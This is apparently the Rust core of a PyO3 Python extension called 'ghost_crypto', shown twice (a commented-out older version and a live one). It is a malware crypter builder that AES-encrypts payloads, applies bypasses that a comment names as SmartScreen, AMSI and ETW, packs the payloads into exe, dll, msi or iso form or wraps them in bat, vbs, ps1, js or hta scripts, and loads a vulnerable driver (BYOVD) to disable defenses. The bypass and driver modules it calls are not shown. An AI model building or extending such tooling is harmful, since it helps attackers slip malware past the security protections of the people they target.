// use pyo3::prelude::*;
// use pyo3::types::PyAny;
// use aes::Aes256;
// use cbc::{Decryptor, Encryptor, block_modes::BlockMode};
// use ctr::Ctr64BE;
// use sha2::{Sha256, Digest};
// use std::io::Write;
// use uuid::Uuid;
// use rand::Rng;

// mod driver;
// mod packer;
// mod bypasses;
// mod formats;
// mod utils;

// // --- Python Exposed Functions ---

// #[pyfunction]
// fn generate_build_uuid() -> String {
//     Uuid::new_v4().to_string()
// }

// #[pyfunction]
// fn aes_encrypt(data: Vec<u8>, key: Vec<u8>) -> PyResult<Vec<u8>> {
//     if key.len() != 32 {
//         return Err(PyErr::new::<pyo3::exceptions::PyValueError, _>("Key must be 32 bytes"));
//     }
    
//     let iv: [u8; 16] = rand::thread_rng().gen();
//     let encryptor = Encryptor::<Aes256>::new_from_slices(&key, &iv).unwrap();
//     let mut ciphertext = encryptor.encrypt_vec(&data);
//     ciphertext.splice(0..0, iv.iter()); // Prepend IV
    
//     Ok(ciphertext)
// }

// #[pyfunction]
// fn aes_decrypt(data: Vec<u8>, key: Vec<u8>) -> PyResult<Vec<u8>> {
//     let iv = &data[0..16];
//     let ciphertext = &data[16..];
    
//     let decryptor = Decryptor::<Aes256>::new_from_slices(&key, iv).unwrap();
//     let plaintext = decryptor.decrypt_vec(ciphertext).unwrap();
    
//     Ok(plaintext)
// }

// #[pyfunction]
// fn generate_aes_key() -> String {
//     let key: [u8; 32] = rand::thread_rng().gen();
//     hex::encode(key)
// }

// #[pyfunction]
// fn hash_payload(data: Vec<u8>) -> String {
//     let mut hasher = Sha256::new();
//     hasher.update(&data);
//     format!("{:x}", hasher.finalize())
// }

// #[pyfunction]
// fn pack_payload(data: Vec<u8>, payload_type: &str, options: &PyAny) -> PyResult<Vec<u8>> {
//     match payload_type {
//         "exe" => packer::pack_exe(data, options),
//         "dll" => packer::pack_dll(data, options),
//         "dotnet" => packer::pack_dotnet(data, options),
//         "pdf" => packer::pack_pdf(data, options),
//         "zip" => packer::pack_zip(data, options),
//         "shellcode" => packer::pack_shellcode(data, options),
//         _ => Ok(data),
//     }
// }

// #[pyfunction]
// fn apply_bypasses(payload: Vec<u8>, options: &PyAny) -> PyResult<Vec<u8>> {
//     bypasses::apply_all(payload, options)
// }

// #[pyfunction]
// fn load_byovd_driver(driver_path: &str) -> PyResult<bool> {
//     driver::load_byovd(driver_path)
// }

// #[pyfunction]
// fn convert_to_msi(exe_data: Vec<u8>, icon_path: Option<&str>) -> PyResult<Vec<u8>> {
//     formats::generate_msi(exe_data, icon_path)
// }

// #[pyfunction]
// fn convert_to_iso(exe_data: Vec<u8>) -> PyResult<Vec<u8>> {
//     formats::generate_iso(exe_data)
// }

// #[pyfunction]
// fn convert_to_apk(exe_data: Vec<u8>) -> PyResult<Vec<u8>> {
//     formats::generate_apk(exe_data)
// }

// #[pyfunction]
// fn convert_to_script(exe_data: Vec<u8>, format: &str, icon_path: Option<&str>) -> PyResult<String> {
//     formats::generate_script(exe_data, format, icon_path)
// }

// #[pymodule]
// fn ghost_crypto(_py: Python<'_>, m: &PyModule) -> PyResult<()> {
//     m.add_function(wrap_pyfunction!(generate_build_uuid, m)?)?;
//     m.add_function(wrap_pyfunction!(aes_encrypt, m)?)?;
//     m.add_function(wrap_pyfunction!(aes_decrypt, m)?)?;
//     m.add_function(wrap_pyfunction!(generate_aes_key, m)?)?;
//     m.add_function(wrap_pyfunction!(hash_payload, m)?)?;
//     m.add_function(wrap_pyfunction!(pack_payload, m)?)?;
//     m.add_function(wrap_pyfunction!(apply_bypasses, m)?)?;
//     m.add_function(wrap_pyfunction!(load_byovd_driver, m)?)?;
//     m.add_function(wrap_pyfunction!(convert_to_msi, m)?)?;
//     m.add_function(wrap_pyfunction!(convert_to_iso, m)?)?;
//     m.add_function(wrap_pyfunction!(convert_to_apk, m)?)?;
//     m.add_function(wrap_pyfunction!(convert_to_script, m)?)?;
//     Ok(())
// }


use pyo3::prelude::*;
use aes::Aes256;
use cbc::{Decryptor, Encryptor, block_modes::BlockMode};
use sha2::{Sha256, Digest};
use uuid::Uuid;
use rand::Rng;
use std::io::Write;

mod bypasses;
mod packer;
mod formats;
mod driver;
mod utils;

#[pyfunction]
fn build_uuid() -> String {
    Uuid::new_v4().to_string()
}

#[pyfunction]
fn generate_key() -> String {
    let key: [u8; 32] = rand::thread_rng().gen();
    hex::encode(key)
}

#[pyfunction]
fn hash_payload(data: Vec<u8>) -> String {
    let mut hasher = Sha256::new();
    hasher.update(&data);
    format!("{:x}", hasher.finalize())
}

#[pyfunction]
fn encrypt_payload(data: Vec<u8>, key_hex: &str) -> PyResult<Vec<u8>> {
    let key = hex::decode(key_hex).unwrap();
    if key.len() != 32 { return Err(PyErr::new::<pyo3::exceptions::PyValueError, _>("Key must be 32 bytes")); }
    
    let iv: [u8; 16] = rand::thread_rng().gen();
    let mut encryptor = Encryptor::<Aes256>::new_from_slices(&key, &iv).unwrap();
    let mut ciphertext = encryptor.encrypt_vec(&data);    
    ciphertext.splice(0..0, iv); 
    Ok(ciphertext)
}

#[pyfunction]
fn decrypt_payload(data: Vec<u8>, key_hex: &str) -> PyResult<Vec<u8>> {
    let key = hex::decode(key_hex).unwrap();
    let iv = &data[0..16];
    let ciphertext = &data[16..];
    let mut decryptor = Decryptor::<Aes256>::new_from_slices(&key, iv).unwrap();
    let plaintext = decryptor.decrypt_vec(ciphertext).unwrap();
    Ok(plaintext)
}

#[pyfunction]
fn run_protector(payload: Vec<u8>, config: &str) -> PyResult<Vec<u8>> {
    // Parse config (JSON)
    let opt: serde_json::Value = serde_json::from_str(config).unwrap();
    let bypass_opts = opt["bypasses"].clone();
    let format_opts = opt["format"].clone();
    
    // 1. Apply Bypasses (SmartScreen, AMSI, ETW)
    let p1 = bypasses::apply_all(payload, &bypass_opts)?;
    
    // 2. Pack (PE/MSI/ISO)
    let p2 = match format_opts.as_str() {
        Some("exe") => packer::pack_exe(p1.clone()),
        Some("dll") => packer::pack_dll(p1.clone()),
        Some("msi") => packer::pack_msi(p1.clone()),
        Some("iso") => packer::pack_iso(p1.clone()),
        _ => p1
    }?;
    
    // 3. Generate Scripts if needed
    match format_opts.as_str() {
        Some("bat") | Some("vbs") | Some("ps1") | Some("js") | Some("hta") => {
            let script = formats::wrap(p2, &format_opts)?;
            Ok(script.into_bytes())
        },
        _ => Ok(p2)
    }
}

#[pyfunction]
fn load_driver(path: &str) -> bool {
    driver::load_byovd(path)
}

#[pymodule]
fn ghost_crypto(_py: Python, m: &PyModule) -> PyResult<()> {
    m.add_function(wrap_pyfunction!(build_uuid, m)?)?;
    m.add_function(wrap_pyfunction!(generate_key, m)?)?;
    m.add_function(wrap_pyfunction!(hash_payload, m)?)?;
    m.add_function(wrap_pyfunction!(encrypt_payload, m)?)?;
    m.add_function(wrap_pyfunction!(decrypt_payload, m)?)?;
    m.add_function(wrap_pyfunction!(run_protector, m)?)?;
    m.add_function(wrap_pyfunction!(load_driver, m)?)?;
    Ok(())
}
